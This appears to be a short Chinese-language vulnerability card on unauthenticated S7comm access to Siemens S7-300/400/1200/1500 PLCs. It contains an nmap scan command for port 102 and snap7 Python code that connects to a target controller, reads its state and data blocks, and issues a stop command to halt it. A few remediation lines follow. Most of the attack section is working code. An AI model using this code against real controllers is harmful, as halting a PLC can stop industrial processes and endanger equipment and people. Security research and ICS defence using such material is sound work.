---
title: [ICS] S7comm 102 PLC 停机
cve: -
severity: critical
cvss: 9.8
product: Siemens S7-300 / 400 / 1200 / 1500
verified: false
sources: 公开资料整理（厂商公告 / 公开分析）
---

## 一句话
S7comm 的 `Stop` 指令可以让 PLC 直接停机，不需要任何认证。

## 检测
```bash
nmap -p 102 --script s7-info <target>
```

返回型号、固件版本、机架槽位。

## 用 snap7
```python
import snap7
c = snap7.client.Client()
c.connect('<target>', 0, 1)        # rack=0, slot=1
print(c.get_cpu_info())
print(c.get_cpu_state())           # S7CpuStatusRun / Stop

# 停机
c.stop()
```

## 只读要点
```python
# 读 DB 块
c.db_read(1, 0, 10)
```

## 修复
```
S7-1200/1500 开启「保护与安全」的访问级别
TIA Portal 里设密码
网络隔离
```
